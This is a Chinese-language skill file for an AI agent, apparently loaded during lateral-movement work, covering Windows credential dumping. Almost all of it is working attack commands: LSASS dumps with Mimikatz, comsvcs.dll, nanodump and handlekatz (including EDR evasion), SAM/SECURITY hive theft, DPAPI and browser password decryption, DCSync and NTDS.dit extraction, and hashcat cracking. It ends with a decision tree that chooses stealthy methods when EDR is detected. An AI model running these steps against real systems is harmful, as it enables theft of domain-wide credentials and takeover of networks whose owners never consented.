# 凭据转储技术

> **AI 加载指令**：当需要 LSASS 转储方法、SAM/SYSTEM 提取、DPAPI 机密、缓存的域凭据以及 NTDS.dit 提取时加载本文档。假定主 [SKILL.md](./SKILL.md) 已加载以了解横向移动技术。

---

## 1. LSASS 内存转储技术

### 方法对比

| 方法 | 工具 | AV 检测风险 | 所需权限 | 备注 |
|---|---|---|---|---|
| MiniDump (comsvcs.dll) | Windows 内置 DLL | 中 | Admin + SeDebugPrivilege | 常被监控 |
| ProcDump | Sysinternals（已签名） | 中-高 | Admin | Microsoft 签名，但广为人知 |
| Mimikatz | 自定义 | 高 | Admin + SeDebugPrivilege | 能力最强，被检测最多 |
| nanodump | 自定义 | 低 | Admin + SeDebugPrivilege | 使用 MiniDumpWriteDump 变体 |
| handlekatz | 自定义 | 低 | Admin | 克隆 LSASS 句柄后再转储 |
| PPLdump | 自定义 | 低 | Admin | 绕过 PPL（Protected Process Light） |
| lsassy | 远程（Impacket） | 中 | Admin SMB 访问 | 远程转储并解析，不落盘 |

### comsvcs.dll MiniDump

```cmd
# Find LSASS PID
tasklist /fi "imagename eq lsass.exe"

# Dump using comsvcs.dll (built-in Windows DLL)
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump PID C:\temp\lsass.dmp full
```

```powershell
# PowerShell variant
$lsass = Get-Process lsass
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $lsass.Id C:\temp\lsass.dmp full
```

### ProcDump（Sysinternals）

```cmd
procdump -ma lsass.exe lsass.dmp -accepteula
```

### Mimikatz（直接读取内存）

```cmd
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords
mimikatz # sekurlsa::wdigest           & REM WDigest plaintext (if enabled)
mimikatz # sekurlsa::kerberos          & REM Kerberos tickets
mimikatz # sekurlsa::msv               & REM NTLM hashes
```

### nanodump（EDR 规避）

```cmd
# Direct syscalls, unhooks NTDLL, avoids API hooks
nanodump.exe --write C:\temp\lsass.dmp
nanodump.exe --fork --write C:\temp\lsass.dmp   & REM Fork process first (stealthier)
```

### handlekatz

```cmd
# Clone LSASS handle from another process (avoids direct LSASS open)
handlekatz.exe --pid LSASS_PID --outfile C:\temp\lsass.dmp
```

### 使用 lsassy 远程转储

```bash
# From Linux — dump and parse remotely
lsassy -u administrator -p password TARGET_IP
lsassy -u administrator -H NTLM_HASH TARGET_IP

# Specific dump method
lsassy -u administrator -p password TARGET_IP -m comsvcs
lsassy -u administrator -p password TARGET_IP -m nanodump
```

### 离线解析转储

```bash
# Mimikatz offline parsing
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords

# pypykatz (Python, cross-platform)
pypykatz lsa minidump lsass.dmp
```

---

## 2. SAM / SYSTEM / SECURITY 注册表配置单元提取

### 本地提取

```cmd
# reg save (requires admin)
reg save HKLM\SAM C:\temp\SAM
reg save HKLM\SYSTEM C:\temp\SYSTEM
reg save HKLM\SECURITY C:\temp\SECURITY

# Volume Shadow Copy
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\temp\SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\temp\SYSTEM
```

### 远程提取

```bash
# Impacket secretsdump (remote, in-memory)
secretsdump.py DOMAIN/administrator:password@TARGET_IP

# With hash
secretsdump.py -hashes :NTLM_HASH DOMAIN/administrator@TARGET_IP

# CrackMapExec
crackmapexec smb TARGET_IP -u administrator -p password --sam
crackmapexec smb TARGET_IP -u administrator -p password --lsa
```

### 离线解析

```bash
# Impacket secretsdump offline
secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL

# Extract local account hashes + cached domain creds + LSA secrets
```

---

## 3. DPAPI 机密

DPAPI 保护浏览器密码、Wi-Fi 密钥、凭据管理器条目等。

### 凭据管理器

```cmd
# List stored credentials
cmdkey /list

# Mimikatz — dump DPAPI credentials
mimikatz # vault::cred
mimikatz # vault::list

# Decrypt DPAPI blobs
mimikatz # dpapi::cred /in:C:\Users\user\AppData\Local\Microsoft\Credentials\{GUID}
```

### 主密钥提取

```cmd
# Get user's DPAPI master keys
mimikatz # sekurlsa::dpapi

# Decrypt master key with domain backup key (requires DA)
mimikatz # lsadump::backupkeys /system:DC01.domain.com /export
mimikatz # dpapi::masterkey /in:masterkey_file /pvk:backup_key.pvk
```

### 浏览器凭据

```bash
# SharpChromium (Chrome/Edge passwords)
SharpChromium.exe logins

# SharpDPAPI (comprehensive DPAPI extraction)
SharpDPAPI.exe triage
SharpDPAPI.exe credentials /server:DC01.domain.com   & REM Using domain backup key

# From Linux with Impacket
dpapi.py backupkeys -t DOMAIN/administrator:password@DC01
```

---

## 4. 缓存的域凭据

Windows 会缓存最近 N 次域登录凭据（默认：10）。

```bash
# Impacket secretsdump extracts these automatically
secretsdump.py DOMAIN/admin:pass@TARGET -just-dc-user cachedcreds

# Format: $DCC2$10240#username#hash
# Crack with hashcat mode 2100
hashcat -m 2100 cached.txt wordlist.txt
```

```cmd
# Mimikatz
mimikatz # lsadump::cache

# Registry location
# HKLM\SECURITY\Cache
```

**注意**：DCC2 哈希破解很慢（GPU 上约 50k/s，而 NTLM 可达数百万/s）。

---

## 5. NTDS.DIT 提取（域控制器）

### 方法 1：ntdsutil（内置）

```cmd
# Create IFM (Install From Media) — includes NTDS.dit + SYSTEM
ntdsutil "ac i ntds" "ifm" "create full C:\temp\ifm" quit quit

# Extract from IFM
secretsdump.py -ntds C:\temp\ifm\Active\ Directory\ntds.dit \
  -system C:\temp\ifm\registry\SYSTEM LOCAL
```

### 方法 2：卷影复制

```cmd
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\temp\ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\temp\SYSTEM
```

### 方法 3：DCSync（无需文件访问）

```bash
# Full dump
secretsdump.py DOMAIN/admin:pass@DC01 -just-dc

# Specific user
secretsdump.py DOMAIN/admin:pass@DC01 -just-dc-user krbtgt

# With Kerberos auth
export KRB5CCNAME=admin.ccache
secretsdump.py -k -no-pass DC01.domain.com -just-dc
```

### 方法 4：esentutl（在使用中复制）

```cmd
esentutl.exe /y /vss C:\Windows\NTDS\ntds.dit /d C:\temp\ntds.dit
```

### 离线解析

```bash
# Full extraction
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL

# With history (previous passwords)
secretsdump.py -ntds ntds.dit -system SYSTEM -history LOCAL

# Just NTLM hashes (for cracking)
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL -outputfile domain_hashes
```

---

## 6. WINDOWS 凭据位置汇总

| 位置 | 内容 | 提取工具 |
|---|---|---|
| LSASS 内存 | NTLM 哈希、Kerberos 票据、明文（WDigest） | Mimikatz, nanodump, lsassy |
| SAM hive | 本地账户 NTLM 哈希 | reg save + secretsdump |
| SECURITY hive | LSA 机密、缓存的域凭据 | reg save + secretsdump |
| SYSTEM hive | Boot key（解密 SAM 所需） | reg save |
| NTDS.dit | 所有域账户哈希 | ntdsutil, VSS, DCSync |
| DPAPI blob | 浏览器密码、Wi-Fi 密钥、凭据管理器 | SharpDPAPI, Mimikatz |
| 凭据管理器 | 已保存的 Windows 凭据 | cmdkey, Mimikatz |
| 组策略首选项 | 旧式加密密码（cpassword） | gpp-decrypt |
| Unattend.xml / sysprep | 安装密码（base64） | 手动提取 |
| web.config / .config | 连接字符串、API 密钥 | 手动搜索 |
| 注册表自启动项 | 服务账户密码 | reg query |

---

## 7. 凭据转储决策树

```
Need to extract credentials
│
├── Have local admin on target?
│   ├── LSASS dump (§1)
│   │   ├── EDR present? → nanodump or handlekatz (stealthy)
│   │   ├── No EDR → Mimikatz or comsvcs.dll (fastest)
│   │   └── Remote only → lsassy from Linux
│   │
│   ├── Local hashes → SAM/SYSTEM extraction (§2)
│   │   ├── Local → reg save
│   │   └── Remote → secretsdump.py or CrackMapExec --sam
│   │
│   └── DPAPI secrets → SharpDPAPI or Mimikatz (§3)
│
├── Have domain admin?
│   ├── DCSync → secretsdump.py (§5, easiest, no file access needed)
│   ├── NTDS.dit extraction → ntdsutil / VSS (§5)
│   └── Domain DPAPI backup key → decrypt all user DPAPI (§3)
│
├── Only have SMB file access (no admin)?
│   ├── Check for GPP passwords (cpassword in SYSVOL)
│   ├── Check for scripts with hardcoded creds
│   └── Check for unattend.xml / web.config files
│
└── Offline dump file (.dmp)?
    ├── LSASS dump → pypykatz / Mimikatz offline (§1)
    └── SAM+SYSTEM → secretsdump.py LOCAL (§2)
```
